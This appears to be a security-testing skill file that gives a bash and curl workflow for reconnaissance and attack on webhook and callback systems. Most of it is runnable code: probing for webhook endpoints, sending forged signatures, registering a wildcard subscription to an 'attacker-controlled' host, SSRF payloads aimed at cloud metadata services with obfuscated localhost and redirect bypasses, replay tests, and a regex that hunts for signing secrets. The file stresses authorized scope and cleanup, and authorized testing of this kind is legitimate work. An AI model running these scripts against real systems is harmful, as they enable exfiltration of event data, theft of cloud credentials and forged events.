---
name: webhook-callback-recon
description: >
  Finding webhook endpoints, callback URLs, event subscription interfaces,
  webhook signing key exposure, replay endpoint discovery, and notification
  delivery mechanisms.
  Use when performing reconnaissance on webhook and callback functionality in web applications.
---

# Webhook and Callback Reconnaissance

## Purpose

Discover and map webhook endpoints, callback URLs, and event notification systems
within a target web application. Webhooks are high-value targets because they often
receive sensitive event data, run with elevated permissions, process external input
with minimal validation, and can be abused for server-side request forgery, data
exfiltration, and business logic manipulation. Understanding the webhook landscape
is critical for comprehensive application security testing.

## Prerequisites

- **curl** — HTTP request crafting and endpoint probing
- **jq** — JSON response parsing
- **ffuf** — Endpoint discovery through fuzzing
- **Burp Suite / mitmproxy** — Traffic interception for passive webhook discovery
- **ngrok / Burp Collaborator** — Callback receiver for out-of-band testing
- **httpx** — Parallel HTTP probing
- **nuclei** — Webhook-related templates
- API documentation access (when available)

## Core Workflow

### Phase 1 — Webhook Endpoint Discovery

Locate webhook receiver endpoints through path enumeration and pattern matching.

```bash
TARGET="https://target.example.com"

# Common webhook path patterns
WEBHOOK_PATHS=(
  "/webhook" "/webhooks" "/api/webhook" "/api/webhooks"
  "/hook" "/hooks" "/api/hooks"
  "/callback" "/callbacks" "/api/callback"
  "/notify" "/notification" "/notifications"
  "/api/notify" "/api/notifications"
  "/events" "/api/events" "/event-handler"
  "/inbound" "/api/inbound" "/incoming"
  "/receiver" "/api/receiver"
  "/postback" "/api/postback"
  "/ipn" "/api/ipn"
  "/stripe/webhook" "/stripe/events"
  "/github/webhook" "/github/events"
  "/slack/events" "/slack/actions" "/slack/commands"
  "/twilio/callback" "/twilio/webhook"
  "/sendgrid/webhook" "/sendgrid/events"
  "/mailgun/webhook"
  "/sns" "/api/sns" "/aws/sns"
  "/pubsub" "/api/pubsub"
  "/zapier/webhook" "/integromat/webhook"
)

echo "=== Webhook Endpoint Discovery ==="
for path in "${WEBHOOK_PATHS[@]}"; do
  STATUS=$(curl -sk -o /dev/null -w "%{http_code}" "${TARGET}${path}")
  if [[ "$STATUS" != "404" && "$STATUS" != "000" ]]; then
    echo "${path} -> HTTP ${STATUS}"
  fi
done | tee webhook_endpoints.txt

# POST method testing on discovered endpoints
grep -v "^$" webhook_endpoints.txt | while IFS= read -r line; do
  PATH_PART=$(echo "$line" | awk '{print $1}')
  POST_STATUS=$(curl -sk -X POST -o /dev/null -w "%{http_code}" \
    "${TARGET}${PATH_PART}" \
    -H "Content-Type: application/json" \
    -d '{"test": true}')
  echo "POST ${PATH_PART} -> HTTP ${POST_STATUS}"
done
```

### Phase 2 — API Documentation and Configuration Analysis

Search for webhook configuration endpoints and documentation.

```bash
# Webhook management API endpoints
MGMT_PATHS=(
  "/api/webhooks" "/api/v1/webhooks" "/api/v2/webhooks"
  "/settings/webhooks" "/admin/webhooks"
  "/api/hooks" "/api/subscriptions"
  "/api/event-subscriptions" "/api/integrations"
  "/developer/webhooks" "/api/developer/webhooks"
)

echo "=== Webhook Management Endpoints ==="
for path in "${MGMT_PATHS[@]}"; do
  for method in GET POST; do
    STATUS=$(curl -sk -X ${method} -o /dev/null -w "%{http_code}" "${TARGET}${path}")
    [[ "$STATUS" != "404" && "$STATUS" != "000" ]] && \
      echo "${method} ${path} -> HTTP ${STATUS}"
  done
done

# API documentation endpoints that may describe webhooks
DOC_PATHS=(
  "/api/docs" "/docs/api" "/developer/docs"
  "/api-docs" "/swagger.json" "/openapi.json"
  "/docs/webhooks" "/api/docs/webhooks"
  "/developer/webhooks/docs"
)

for path in "${DOC_PATHS[@]}"; do
  STATUS=$(curl -sk -o /dev/null -w "%{http_code}" "${TARGET}${path}")
  if [[ "$STATUS" == "200" ]]; then
    echo "DOCS: ${TARGET}${path}"
    # Search documentation for webhook details
    curl -sk "${TARGET}${path}" | grep -ioP '(?:webhook|callback|event|subscription|notify)[^"<]*' | \
      head -20
  fi
done

# Check for webhook-related HTML forms in the web UI
curl -sk "${TARGET}/settings" -o settings_page.html 2>/dev/null
grep -ioP '(?:webhook|callback|endpoint|url|hook)[^"]*(?:url|endpoint|uri)' settings_page.html 2>/dev/null
```

### Phase 3 — Event Type and Subscription Enumeration

Discover supported event types and subscription mechanisms.

```bash
# Attempt to list available webhook events
echo "=== Event Type Enumeration ==="
EVENT_LIST_PATHS=(
  "/api/webhooks/events"
  "/api/webhook-events"
  "/api/events/types"
  "/api/v1/event-types"
  "/api/hooks/events"
)

for path in "${EVENT_LIST_PATHS[@]}"; do
  RESP=$(curl -sk "${TARGET}${path}")
  if echo "$RESP" | jq -e . 2>/dev/null >/dev/null; then
    echo "Event types at ${path}:"
    echo "$RESP" | jq .
    break
  fi
done

# Common webhook event types to probe
EVENT_TYPES=(
  "user.created" "user.updated" "user.deleted"
  "order.created" "order.completed" "order.cancelled"
  "payment.success" "payment.failed" "payment.refunded"
  "invoice.created" "invoice.paid" "invoice.overdue"
  "subscription.created" "subscription.cancelled"
  "message.received" "message.sent"
  "push" "pull_request" "issues" "release"
  "customer.created" "charge.succeeded" "charge.failed"
)

# Try to create a webhook subscription (requires auth usually)
echo "=== Subscription Attempt ==="
curl -sk -X POST "${TARGET}/api/webhooks" \
  -H "Content-Type: application/json" \
  -d '{
    "url": "https://attacker-controlled.example.com/hook",
    "events": ["*"],
    "active": true
  }' | jq .

# Check for existing subscriptions (may leak other subscriber URLs)
curl -sk "${TARGET}/api/webhooks" | jq . 2>/dev/null
```

### Phase 4 — Webhook Signing and Verification Analysis

Analyze how webhooks are signed and verify whether signing can be bypassed.

```bash
# Check for signing key exposure in configuration
echo "=== Signing Key Exposure Check ==="
SIGNING_PATHS=(
  "/api/webhooks/signing-key"
  "/api/webhooks/secret"
  "/settings/webhooks/secret"
  "/api/webhook-signing-secret"
)

for path in "${SIGNING_PATHS[@]}"; do
  RESP=$(curl -sk "${TARGET}${path}")
  STATUS=$(curl -sk -o /dev/null -w "%{http_code}" "${TARGET}${path}")
  [[ "$STATUS" == "200" ]] && echo "SIGNING KEY ENDPOINT: ${path} -> ${RESP}"
done

# Check JS bundles for signing secrets
if [[ -d "recon_js/" ]]; then
  rg -oP '(?:webhook[_-]?secret|signing[_-]?key|whsec_)["\x27:\s=]+["\x27]([^"\x27]{8,})["\x27]' \
    recon_js/ 2>/dev/null
fi

# Test webhook endpoint with various signature schemes
WEBHOOK_EP="${TARGET}/webhook"

# Test without any signature
curl -sk -X POST "${WEBHOOK_EP}" \
  -H "Content-Type: application/json" \
  -d '{"event":"test","data":{}}' \
  -w "\nNo-sig: %{http_code}\n"

# Test with common signature headers
PAYLOAD='{"event":"test","data":{}}'
# Stripe-style signature
curl -sk -X POST "${WEBHOOK_EP}" \
  -H "Content-Type: application/json" \
  -H "Stripe-Signature: t=1234567890,v1=fake_signature" \
  -d "$PAYLOAD" -w "\nStripe-sig: %{http_code}\n"

# GitHub-style signature
curl -sk -X POST "${WEBHOOK_EP}" \
  -H "Content-Type: application/json" \
  -H "X-Hub-Signature-256: sha256=fake_signature" \
  -d "$PAYLOAD" -w "\nGitHub-sig: %{http_code}\n"

# Slack-style signature
curl -sk -X POST "${WEBHOOK_EP}" \
  -H "Content-Type: application/json" \
  -H "X-Slack-Signature: v0=fake_signature" \
  -H "X-Slack-Request-Timestamp: $(date +%s)" \
  -d "$PAYLOAD" -w "\nSlack-sig: %{http_code}\n"

# Generic HMAC signature
curl -sk -X POST "${WEBHOOK_EP}" \
  -H "Content-Type: application/json" \
  -H "X-Signature: fake_hmac_signature" \
  -H "X-Webhook-Signature: fake_hmac_signature" \
  -d "$PAYLOAD" -w "\nGeneric-sig: %{http_code}\n"
```

### Phase 5 — Callback URL Testing (SSRF Potential)

Test webhook registration for server-side request forgery vulnerabilities.

```bash
# Start a callback receiver (ngrok, Burp Collaborator, or custom)
# CALLBACK_URL should be your controlled receiver
CALLBACK_URL="https://your-receiver.example.com/webhook-test"

# Test webhook URL registration with various targets
SSRF_URLS=(
  "${CALLBACK_URL}"
  "http://127.0.0.1/"
  "http://localhost/"
  "http://169.254.169.254/latest/meta-data/"
  "http://metadata.google.internal/computeMetadata/v1/"
  "http://100.100.100.200/latest/meta-data/"
  "http://[::1]/"
  "http://0x7f000001/"
  "http://2130706433/"
  "http://017700000001/"
  "http://internal-service.local/"
)

echo "=== SSRF via Webhook URL Registration ==="
for url in "${SSRF_URLS[@]}"; do
  echo "Testing: ${url}"
  RESP=$(curl -sk -X POST "${TARGET}/api/webhooks" \
    -H "Content-Type: application/json" \
    -d "{\"url\": \"${url}\", \"events\": [\"test\"]}" 2>/dev/null)
  STATUS=$(echo "$RESP" | jq -r '.status // .error // .message // empty' 2>/dev/null)
  echo "  Response: ${STATUS:-$(echo "$RESP" | head -1)}"
done

# Test webhook verification/test-send feature
echo "=== Webhook Verification SSRF ==="
curl -sk -X POST "${TARGET}/api/webhooks/test" \
  -H "Content-Type: application/json" \
  -d "{\"url\": \"${CALLBACK_URL}\"}" | jq .

# Check if webhooks support redirect following
curl -sk -X POST "${TARGET}/api/webhooks" \
  -H "Content-Type: application/json" \
  -d "{\"url\": \"https://httpbin.org/redirect-to?url=http://169.254.169.254/latest/meta-data/\", \"events\": [\"test\"]}" | jq .
```

### Phase 6 — Replay and Retry Mechanism Analysis

Understand webhook delivery retry behavior for replay attack potential.

```bash
# Check for replay endpoints
REPLAY_PATHS=(
  "/api/webhooks/replay"
  "/api/webhooks/retry"
  "/api/webhooks/resend"
  "/api/webhook-deliveries"
  "/api/webhooks/logs"
  "/api/webhooks/history"
  "/api/webhooks/attempts"
)

echo "=== Replay / Delivery History ==="
for path in "${REPLAY_PATHS[@]}"; do
  STATUS=$(curl -sk -o /dev/null -w "%{http_code}" "${TARGET}${path}")
  if [[ "$STATUS" != "404" && "$STATUS" != "000" ]]; then
    echo "${path} -> HTTP ${STATUS}"
    curl -sk "${TARGET}${path}" | jq '.[0:3]' 2>/dev/null
  fi
done

# Test replay protection
# Send the same payload twice with the same event ID
EVENT_ID="evt_test_$(date +%s)"
for i in 1 2; do
  echo "=== Delivery attempt ${i} ==="
  curl -sk -X POST "${TARGET}/webhook" \
    -H "Content-Type: application/json" \
    -H "X-Event-ID: ${EVENT_ID}" \
    -H "X-Webhook-ID: ${EVENT_ID}" \
    -d "{\"id\": \"${EVENT_ID}\", \"event\": \"test\", \"attempt\": ${i}}" \
    -w "\nHTTP: %{http_code}\n"
done

# Check for timestamp validation
# Send with an old timestamp
curl -sk -X POST "${TARGET}/webhook" \
  -H "Content-Type: application/json" \
  -H "X-Webhook-Timestamp: 1000000000" \
  -d '{"event":"test"}' \
  -w "\nOld timestamp: %{http_code}\n"
```

### Phase 7 — Reporting and Attack Surface Map

Compile all webhook reconnaissance findings.

```bash
cat <<REPORT > webhook_recon_report.txt
=== Webhook & Callback Reconnaissance Report ===
Target: ${TARGET}
Date: $(date -u +%Y-%m-%dT%H:%M:%SZ)

--- Discovered Webhook Endpoints ---
$(cat webhook_endpoints.txt 2>/dev/null)

--- Webhook Management ---
Management API: [endpoint if found]
Documentation: [doc endpoint if found]
Authentication required: [yes/no]

--- Event Types ---
Supported events: [list]
Wildcard subscription: [possible/blocked]

--- Signing & Verification ---
Signing mechanism: [HMAC-SHA256/RSA/None]
Signature header: [header name]
Signing key exposure: [yes/no]
Unsigned requests accepted: [yes/no]

--- SSRF Potential ---
URL validation: [strict/weak/none]
Internal IP blocking: [yes/no/bypassable]
Redirect following: [yes/no]

--- Replay Protection ---
Event ID deduplication: [yes/no]
Timestamp validation: [yes/no]
Delivery history accessible: [yes/no]

--- Security Assessment ---
1. Webhook signature verification: [enforced/weak/absent]
2. SSRF via callback registration: [vulnerable/mitigated]
3. Replay attack protection: [present/absent]
4. Rate limiting on webhook delivery: [present/absent]
5. Event data sensitivity: [high/medium/low]

--- Recommendations for Further Testing ---
- Test webhook payload injection for downstream processing
- Verify SSRF filter bypass techniques
- Test race conditions in webhook delivery
- Check for business logic abuse via event replay
- Verify webhook secret rotation mechanism
REPORT
```

## Quick Reference

| Task | Command / Tool |
|---|---|
| Endpoint discovery | `ffuf` / `curl` loop over webhook paths |
| Signing analysis | Send requests with/without signature headers |
| SSRF testing | Register callback URLs pointing to internal hosts |
| Replay testing | Resend identical payloads with same event IDs |
| Event enumeration | Probe event-type listing endpoints |
| Key exposure scan | Check JS bundles and config endpoints |
| Delivery history | Query webhook logs/attempts endpoints |
| Callback receiver | ngrok / Burp Collaborator / interactsh |

## Constraints

- Webhook registration with external URLs may create persistent subscriptions; track and clean up test webhooks
- SSRF testing via webhook URLs may access internal services; ensure all targets are within authorized scope
- Webhook deliveries to your callback receiver may contain production data; handle with appropriate confidentiality
- Rate limiting on webhook endpoints may be different from the main application; adjust probe frequency
- Some webhook systems send verification challenges before activating subscriptions; your callback receiver must respond correctly
- Signing key exposure is a critical finding; report immediately per engagement disclosure protocol
- Do not replay webhook events that trigger real business actions (payments, orders, deployments) in production
- Webhook endpoints often have less security scrutiny than main API endpoints; document all findings including informational items
- Test cleanup is important: deregister any webhook subscriptions created during testing
